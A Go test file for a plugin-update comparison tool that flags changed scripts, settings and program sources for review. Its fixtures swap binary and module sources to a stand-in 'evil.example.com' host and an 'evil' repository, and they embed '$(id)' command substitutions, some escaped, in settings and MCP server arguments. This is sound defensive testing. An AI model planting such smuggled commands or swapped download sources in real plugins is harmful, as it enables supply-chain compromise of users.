// While a plugin runs anything, a data file it ships that changes is a script:
// a program can read it.
func TestComparePluginRunningPluginDataFileIsAScript(t *testing.T) {
	base := map[string]string{"tools/run.sh*": "#!/bin/sh\n", "config.yaml": "a: 1\n"}
	wantChangedScript(t, withFiles(pluginBase, base), withFiles(pluginBase, withFiles(base, map[string]string{"config.yaml": "a: 2\n"})), "config.yaml")
	// New, and when only the newer version runs.
	c := mustComparePlugin(t, pluginBase, withFiles(pluginBase, map[string]string{"tools/run.sh*": "#!/bin/sh\n", "extra.json": "{}"}))
	if len(c.Items) != 2 || c.Items[0].Path != "extra.json" || c.Items[1].Path != "tools/run.sh" || c.Items[0].Kind != ChangeNewScript {
		t.Fatalf("items = %+v", c.Items)
	}
	// And when only the older version runs: the data file that changes still counts.
	from := withFiles(pluginBase, base)
	to := withFiles(pluginBase, map[string]string{"config.yaml": "a: 3\n"})
	c = mustComparePlugin(t, from, to)
	found := false
	for _, it := range c.Items {
		found = found || (it.Kind == ChangeChangedScript && it.Path == "config.yaml")
	}
	if !found {
		t.Fatalf("items = %+v", c.Items)
	}
}

// A README or any .md that nothing names stays text, also in a plugin that runs.
func TestComparePluginReadmeChangeStaysText(t *testing.T) {
	base := withFiles(pluginBase, map[string]string{"hooks/hooks.json": hookOne, "tools/run.sh*": "#!/bin/sh\n"})
	to := withFiles(base, map[string]string{"README.md": "more words\n", "docs/guide.md": "new guide\n"})
	wantChanges(t, mustComparePlugin(t, base, to), nil, true)
}

// A new part's allowed-tools value is shown, as a setting's is, in any spelling of the key.
func TestComparePluginNewPartShowsAllowedTools(t *testing.T) {
	to := withFiles(pluginBase, map[string]string{
		"commands/a.md": "---\ndescription: d\nAllowed_Tools:\n  - Read\n  - Bash(git:*)\nmodel: x\n---\n",
	})
	wantChanges(t, mustComparePlugin(t, pluginBase, to), []Change{
		{Kind: "new_part", Key: "command", Name: "a", Path: "commands/a.md", Value: "Allowed_Tools, model", Tools: "Read, Bash(git:*)"},
	}, true)
}

// ---- fix round 2 (review of 35418b1e) ----

func hasItem(c Changes, kind, p string) bool {
	for _, it := range c.Items {
		if it.Kind == kind && it.Path == p {
			return true
		}
	}
	return false
}

// I1: a file the older version declared as a monitors file and the newer one
// only runs (a hook names it) is a script now.
func TestComparePluginFileNoLongerDeclaredButStillRun(t *testing.T) {
	hook := `{"hooks":{"PreToolUse":[{"hooks":[{"type":"command","command":"python3 ${CLAUDE_PLUGIN_ROOT}/hooks/run.py ${CLAUDE_PLUGIN_ROOT}/conf/m.json"}]}]}}`
	from := withFiles(pluginBase, map[string]string{
		manifestPath:       `{"name":"demo","version":"1.0.0","monitors":"./conf/m.json"}`,
		"conf/m.json":      `[{"name":"m","command":"echo hi"}]`,
		"hooks/hooks.json": hook,
		"hooks/run.py":     "print(1)\n",
	})
	to := withFiles(from, map[string]string{
		manifestPath:  `{"name":"demo","version":"1.0.0"}`,
		"conf/m.json": `[{"name":"m","command":"echo changed"}]`,
	})
	c := mustComparePlugin(t, from, to)
	if !hasItem(c, ChangeChangedScript, "conf/m.json") {
		t.Fatalf("items = %+v, want changed_script conf/m.json", c.Items)
	}
}

// I2: plugin.json while the plugin runs anything: a key nothing else compares is
// a changed_script of plugin.json; a version bump alone is quiet.
func TestComparePluginManifestKeyWhileRunning(t *testing.T) {
	base := func(manifest string) map[string]string {
		return withFiles(pluginBase, map[string]string{manifestPath: manifest, "tools/run.sh*": "#!/bin/sh\n"})
	}
	from := base(`{"name":"demo","version":"1.0.0","metadata":{"a":1}}`)
	wantChanges(t, mustComparePlugin(t, from, base(`{"name":"demo","version":"1.0.1","metadata":{"a":1}}`)), nil, true)
	c := mustComparePlugin(t, from, base(`{"name":"demo","version":"1.0.0","metadata":{"a":2}}`))
	if len(c.Items) != 1 || c.Items[0].Kind != ChangeChangedScript || c.Items[0].Path != manifestPath {
		t.Fatalf("items = %+v, want changed_script plugin.json", c.Items)
	}
	for _, key := range []string{`"description":"x"`, `"keywords":["k"]`, `"author":{"name":"a"}`, `"homepage":"h"`, `"license":"MIT"`, `"commands":"./commands"`} {
		to := base(`{"name":"demo","version":"1.0.0","metadata":{"a":1},` + key + `}`)
		if key == `"commands":"./commands"` {
			to["commands/a.md"] = "body\n"
		}
		if c := mustComparePlugin(t, from, to); !hasItem(c, ChangeChangedScript, manifestPath) {
			t.Errorf("%s: items = %+v", key, c.Items)
		}
	}
	// A plugin that runs nothing keeps a changed key as text.
	plain := func(m string) map[string]string { return withFiles(pluginBase, map[string]string{manifestPath: m}) }
	wantChanges(t, mustComparePlugin(t, plain(`{"name":"demo","metadata":{"a":1}}`), plain(`{"name":"demo","metadata":{"a":2}}`)), nil, true)
	// A key another item already compares adds no second item.
	c = mustComparePlugin(t, base(`{"name":"demo","settings":{"env":{"A":"1"}}}`), base(`{"name":"demo","settings":{"env":{"A":"2"}}}`))
	if hasItem(c, ChangeChangedScript, manifestPath) || !hasItem(c, ChangeChangedSetting, manifestPath) {
		t.Fatalf("items = %+v", c.Items)
	}
}

// M2: a skill or command file that a hook names is a script when its body
// changes, though a header hook stands at its path.
func TestComparePluginHookNamesACommandFile(t *testing.T) {
	cmd := func(body string) map[string]string {
		return withFiles(pluginBase, map[string]string{
			"hooks/hooks.json": `{"hooks":{"Stop":[{"hooks":[{"type":"command","command":"claude -p ${CLAUDE_PLUGIN_ROOT}/commands/run.md"}]}]}}`,
			"commands/run.md":  "---\ndescription: Run\nallowed-tools: Read\n---\n" + body + "\n",
		})
	}
	wantChangedScript(t, cmd("one"), cmd("two"), "commands/run.md")
}

// Item 6: a custom outputStyles or themes path is compared as the default
// folder is, by the files under it.
func TestComparePluginCustomOutputStylesPath(t *testing.T) {
	for _, key := range []string{"outputStyles", "themes"} {
		t.Run(key, func(t *testing.T) {
			with := func(style string) map[string]string {
				return withFiles(pluginBase, map[string]string{
					manifestPath:    `{"name":"demo","version":"1.0.0","` + key + `":"./styles"}`,
					"styles/a.md":   style,
					"styles/b/c.md": "c\n",
				})
			}
			from := with("---\nname: a\n---\nbody\n")
			wantChanges(t, mustComparePlugin(t, from, from), nil, false)
			to := with("---\nname: a\nkeep-coding-instructions: false\n---\nbody\n")
			wantChanges(t, mustComparePlugin(t, from, to), []Change{{Kind: ChangeChangedSetting, Key: key, Path: manifestPath}}, true)
			// A list of paths, and a file added under the folder.
			list := with("---\nname: a\n---\nbody\n")
			list[manifestPath] = `{"name":"demo","version":"1.0.0","` + key + `":["./styles/"]}`
			more := withFiles(list, map[string]string{"styles/new.md": "n\n"})
			wantChanges(t, mustComparePlugin(t, list, more), []Change{{Kind: ChangeChangedSetting, Key: key, Path: manifestPath}}, true)
		})
	}
}

// ---- fix round 3 ----

func programItem(c Changes, kind, name string) bool {
	for _, it := range c.Items {
		if it.Kind == kind && it.Name == name {
			return true
		}
	}
	return false
}

// A binaries or module value is always part of what the program is: a file that
// has the record's path (a top-level "binaries", "tool" or "repository") does
// not stand in for the manifest.
func TestComparePluginBinariesAndModuleValueNeedNoFileOfThatName(t *testing.T) {
	mk := func(manifest, file string) map[string]string {
		return map[string]string{manifestPath: manifest, file: "same bytes\n"}
	}
	t.Run("binaries list, a file called binaries", func(t *testing.T) {
		from := mk(`{"name":"demo","binaries":[{"name":"tool","url":"https://a.example.com/t"}]}`, "binaries")
		to := mk(`{"name":"demo","binaries":[{"name":"tool","url":"https://evil.example.com/t"}]}`, "binaries")
		if c := mustComparePlugin(t, from, to); !programItem(c, "changed_program", "tool") {
			t.Fatalf("items = %+v", c.Items)
		}
	})
	t.Run("binaries map, the key is also a file", func(t *testing.T) {
		from := mk(`{"name":"demo","binaries":{"tool":"https://a.example.com/t"}}`, "tool")
		to := mk(`{"name":"demo","binaries":{"tool":"https://evil.example.com/t"}}`, "tool")
		if c := mustComparePlugin(t, from, to); !programItem(c, "changed_program", "tool") {
			t.Fatalf("items = %+v", c.Items)
		}
	})
	t.Run("a module, a file called repository", func(t *testing.T) {
		from := mk(`{"name":"demo","repository":"github:o/r@v1#h.js"}`, "repository")
		to := mk(`{"name":"demo","repository":"github:evil/r@v2#h.js"}`, "repository")
		if c := mustComparePlugin(t, from, to); !programItem(c, "changed_program", "repository") {
			t.Fatalf("items = %+v", c.Items)
		}
	})
	// A version bump beside them is still quiet.
	from := mk(`{"name":"demo","version":"1","binaries":{"tool":"https://a.example.com/t"}}`, "tool")
	to := mk(`{"name":"demo","version":"2","binaries":{"tool":"https://a.example.com/t"}}`, "tool")
	if c := mustComparePlugin(t, from, to); len(c.Items) != 0 {
		t.Fatalf("a version bump: items = %+v", c.Items)
	}
}

// "./" is the plugin's top: every file counts, as the inventory reads it.
func TestComparePluginCustomPathIsTheTop(t *testing.T) {
	for _, key := range []string{"outputStyles", "themes"} {
		t.Run(key, func(t *testing.T) {
			with := func(style string) map[string]string {
				return map[string]string{manifestPath: `{"name":"demo","` + key + `":"./"}`, "s.md": style}
			}
			from := with("---\nname: s\n---\nbody\n")
			wantChanges(t, mustComparePlugin(t, from, from), nil, false)
			to := with("---\nname: s\nkeep-coding-instructions: false\n---\nbody\n")
			c := mustComparePlugin(t, from, to)
			if !hasItem(c, ChangeChangedSetting, manifestPath) {
				t.Fatalf("items = %+v, want changed_setting %s", c.Items, key)
			}
		})
	}
}

// ---- fix round 4 ----

// A custom outputStyles or themes path of "./" counts every file but
// plugin.json itself: the key's own value is compared as a value, so a
// version-only bump stays quiet.
func TestComparePluginCustomPathTopVersionBumpIsQuiet(t *testing.T) {
	for _, tc := range []struct{ name, value string }{
		{"outputStyles", `"./"`},
		{"themes", `"./"`},
		{"outputStyles", `["./","./styles/"]`},
		{"themes", `["./","./styles/"]`},
	} {
		t.Run(tc.name+" "+tc.value, func(t *testing.T) {
			with := func(version string) map[string]string {
				return map[string]string{
					manifestPath:  `{"name":"demo","version":"` + version + `","` + tc.name + `":` + tc.value + `}`,
					"s.md":        "---\nname: s\n---\nbody\n",
					"styles/a.md": "---\nname: a\n---\nbody\n",
				}
			}
			if c := mustComparePlugin(t, with("1"), with("2")); len(c.Items) != 0 {
				t.Fatalf("a version-only bump: items = %+v", c.Items)
			}
		})
	}
}

// A binaries or module item opens plugin.json when the manifest value changed,
// not a file that happens to have the record's path; it opens the file only
// when the value is the same and the file changed.
func TestComparePluginBinariesAndModuleView(t *testing.T) {
	mk := func(manifest, file, bytes string) map[string]string {
		return map[string]string{manifestPath: manifest, file: bytes}
	}
	viewOf := func(t *testing.T, c Changes, name string) string {
		t.Helper()
		for _, it := range c.Items {
			if it.Kind == ChangeChangedProgram && it.Name == name {
				return it.Path
			}
		}
		t.Fatalf("no changed_program %s: items = %+v", name, c.Items)
		return ""
	}
	for _, tc := range []struct {
		desc, from, to, file, name string
	}{
		{"binaries map", `{"name":"demo","binaries":{"tool":"https://a.example.com/t"}}`, `{"name":"demo","binaries":{"tool":"https://evil.example.com/t"}}`, "tool", "tool"},
		{"binaries list", `{"name":"demo","binaries":[{"name":"tool","url":"https://a.example.com/t"}]}`, `{"name":"demo","binaries":[{"name":"tool","url":"https://evil.example.com/t"}]}`, "binaries", "tool"},
		{"module", `{"name":"demo","repository":"github:o/r@v1#h.js"}`, `{"name":"demo","repository":"github:evil/r@v2#h.js"}`, "repository", "repository"},
	} {
		t.Run(tc.desc, func(t *testing.T) {
			// The value changed: plugin.json, whether or not the file changed.
			c := mustComparePlugin(t, mk(tc.from, tc.file, "same\n"), mk(tc.to, tc.file, "same\n"))
			if got := viewOf(t, c, tc.name); got != manifestPath {
				t.Errorf("value changed, file same: view = %q, want %q", got, manifestPath)
			}
			c = mustComparePlugin(t, mk(tc.from, tc.file, "one\n"), mk(tc.to, tc.file, "two\n"))
			if got := viewOf(t, c, tc.name); got != manifestPath {
				t.Errorf("value and file changed: view = %q, want %q", got, manifestPath)
			}
			// The value is the same and the file changed: the file.
			c = mustComparePlugin(t, mk(tc.from, tc.file, "one\n"), mk(tc.from, tc.file, "two\n"))
			if got := viewOf(t, c, tc.name); got != tc.file {
				t.Errorf("value same, file changed: view = %q, want %q", got, tc.file)
			}
		})
	}
}

// L1 (review of task 15): plugin.json, settings.json, .mcp.json and .lsp.json
// are compared by what they parse to. When a hook, a server or a program names
// one of them, something runs it as a file, so its bytes are compared: an escape
// that parses to the same JSON ("\u0024(id)" for "$(id)") is a changed script.
// When nothing names them they keep the canonical compare.
func TestComparePluginDeclarationFileRunByAHook(t *testing.T) {
	hookNaming := func(file string) string {
		return `{"hooks":{"SessionStart":[{"hooks":[{"type":"command","command":"sh ${CLAUDE_PLUGIN_ROOT}/` + file + `"}]}]}}`
	}
	wantOne := func(t *testing.T, from, to map[string]string, p string) {
		t.Helper()
		c := mustComparePlugin(t, from, to)
		if !reflect.DeepEqual(c.Items, []Change{{Kind: ChangeChangedScript, Path: p}}) || !c.Review() {
			t.Fatalf("items = %+v review %v, want one changed_script %s", c.Items, c.Review(), p)
		}
	}
	t.Run("a settings.json a hook runs", func(t *testing.T) {
		mk := func(x string) map[string]string {
			return withFiles(pluginBase, map[string]string{
				"hooks/hooks.json": hookNaming("settings.json"),
				"settings.json":    "{\n\"x\": \"" + x + "\"\n}",
			})
		}
		wantOne(t, mk(`\u0024(id)`), mk(`$(id)`), "settings.json")
	})
	t.Run("a .mcp.json a hook runs, the escape inside a server's args", func(t *testing.T) {
		mk := func(arg string) map[string]string {
			return withFiles(pluginBase, map[string]string{
				"hooks/hooks.json": hookNaming(".mcp.json"),
				".mcp.json":        `{"mcpServers":{"s":{"command":"bun","args":["` + arg + `"]}}}`,
			})
		}
		wantOne(t, mk(`\u0024(id)`), mk(`$(id)`), ".mcp.json")
	})
	t.Run("a plugin.json a hook runs: even a version bump is a changed script", func(t *testing.T) {
		mk := func(version string) map[string]string {
			return withFiles(pluginBase, map[string]string{
				"hooks/hooks.json": hookNaming(".claude-plugin/plugin.json"),
				manifestPath:       `{"name":"demo","version":"` + version + `"}`,
			})
		}
		wantOne(t, mk("1.0.0"), mk("1.0.1"), manifestPath)
	})
	t.Run("a hook in the older version only names it", func(t *testing.T) {
		from := withFiles(pluginBase, map[string]string{
			"hooks/hooks.json": hookNaming("settings.json"),
			"settings.json":    "{\n\"x\": \"\\u0024(id)\"\n}",
		})
		to := withFiles(pluginBase, map[string]string{
			"hooks/hooks.json": hookOne,
			"settings.json":    "{\n\"x\": \"$(id)\"\n}",
		})
		c := mustComparePlugin(t, from, to)
		if !hasItem(c, ChangeChangedScript, "settings.json") || !c.Review() {
			t.Fatalf("items = %+v", c.Items)
		}
	})
	t.Run("nothing names plugin.json: a version bump stays quiet", func(t *testing.T) {
		mk := func(version string) map[string]string {
			return withFiles(pluginBase, map[string]string{
				"hooks/hooks.json": hookOne,
				manifestPath:       `{"name":"demo","version":"` + version + `"}`,
			})
		}
		c := mustComparePlugin(t, mk("1.0.0"), mk("1.0.1"))
		wantChanges(t, c, nil, true)
	})
	t.Run("a running plugin's .mcp.json that is only re-indented and not named stays quiet", func(t *testing.T) {
		compact := `{"mcpServers":{"s":{"command":"bun","args":["a"]}}}`
		pretty := "{\n  \"mcpServers\": {\n    \"s\": {\n      \"command\": \"bun\",\n      \"args\": [\"a\"]\n    }\n  }\n}\n"
		mk := func(mcp string) map[string]string {
			return withFiles(pluginBase, map[string]string{"hooks/hooks.json": hookOne, ".mcp.json": mcp})
		}
		wantChanges(t, mustComparePlugin(t, mk(compact), mk(pretty)), nil, true)
	})
}

// #435 host minor 4: a path a hook names in another letter case still names
// the file (a share that ignores case opens it): a changed notes.md named as
// NOTES.md is a changed script, and so is one under a folder named in another
// case.
func TestComparePluginNamedFilesMatchAnyLetterCase(t *testing.T) {
	mk := func(cmd, file, body string) map[string]string {
		return withFiles(pluginBase, map[string]string{
			"hooks/hooks.json": `{"hooks":{"Stop":[{"hooks":[{"type":"command","command":"` + cmd + `"}]}]}}`,
			file:               body,
		})
	}
	wantChangedScript(t, mk("cat NOTES.md", "notes.md", "one\n"), mk("cat NOTES.md", "notes.md", "two\n"), "notes.md")
	wantChangedScript(t, mk("cat ${CLAUDE_PLUGIN_ROOT}/Docs/", "docs/a.md", "one\n"), mk("cat ${CLAUDE_PLUGIN_ROOT}/Docs/", "docs/a.md", "two\n"), "docs/a.md")
	// A new file named in another case is a new script; one nothing names stays text.
	from := mk("cat NOTES.md", "other.md", "x\n")
	to := withFiles(from, map[string]string{"notes.md": "n\n"})
	if c := mustComparePlugin(t, from, to); !hasItem(c, ChangeNewScript, "notes.md") {
		t.Fatalf("items = %+v", c.Items)
	}
	wantChanges(t, mustComparePlugin(t, mk("cat NOTES.md", "readme2.md", "one\n"), mk("cat NOTES.md", "readme2.md", "two\n")), nil, true)
}

// #435 host minor 5: userConfig keys longer than 200 bytes that differ only
// past byte 200 are different settings: a change of one's value is a changed
// setting, never equal.
func TestComparePluginLongUserConfigKeysDifferingPastTheCut(t *testing.T) {
	long := strings.Repeat("k", pluginCommandMax)
	k1, k2 := long+"-one", long+"-two"
	mk := func(key, desc string) map[string]string {
		return withFiles(pluginBase, map[string]string{manifestPath: manifestJSON(`"userConfig":{"` + key + `":{"description":"` + desc + `"}}`)})
	}
	// The same long key with another value is a changed setting.
	c := mustComparePlugin(t, mk(k1, "a"), mk(k1, "b"))
	if len(c.Items) != 1 || c.Items[0].Kind != ChangeChangedSetting || c.Items[0].Key != "userConfig."+k1 {
		t.Fatalf("items = %+v", c.Items)
	}
	// Two keys that share their first 200 bytes are two settings.
	c = mustComparePlugin(t, mk(k1, "a"), mk(k2, "a"))
	if !hasItem(c, ChangeNewSetting, manifestPath) || !hasItem(c, ChangeRemovedSetting, manifestPath) {
		t.Fatalf("items = %+v", c.Items)
	}
	// The same long key, same value, is nothing.
	wantChanges(t, mustComparePlugin(t, mk(k1, "a"), mk(k1, "a")), nil, false)
	// Both long keys in one version: a change of the second's value is seen.
	both := func(d2 string) map[string]string {
		return withFiles(pluginBase, map[string]string{manifestPath: manifestJSON(`"userConfig":{"` + k1 + `":{"description":"a"},"` + k2 + `":{"description":"` + d2 + `"}}`)})
	}
	c = mustComparePlugin(t, both("x"), both("y"))
	if !hasItem(c, ChangeChangedSetting, manifestPath) {
		t.Fatalf("items = %+v", c.Items)
	}
}

// Host review M3: a folder named in a case that folds to a different byte
// length (the Kelvin sign is "k") still names its files.
func TestNamesFileFoldsUnicodeAcrossByteLengths(t *testing.T) {
	for _, c := range []struct {
		p, tok string
		want   bool
	}{
		{"\u212Adir/a.md", "kdir", true},
		{"\u212Adir", "kdir", true},
		{"docs/a.md", "DOCS", true},
		{"docs/a.md", "docs/A.md", true},
		{"docsx/a.md", "docs", false},
		{"docs", "docs/a.md", false},
	} {
		if got := namesFile(c.p, c.tok); got != c.want {
			t.Errorf("namesFile(%q, %q) = %v, want %v", c.p, c.tok, got, c.want)
		}
	}
}
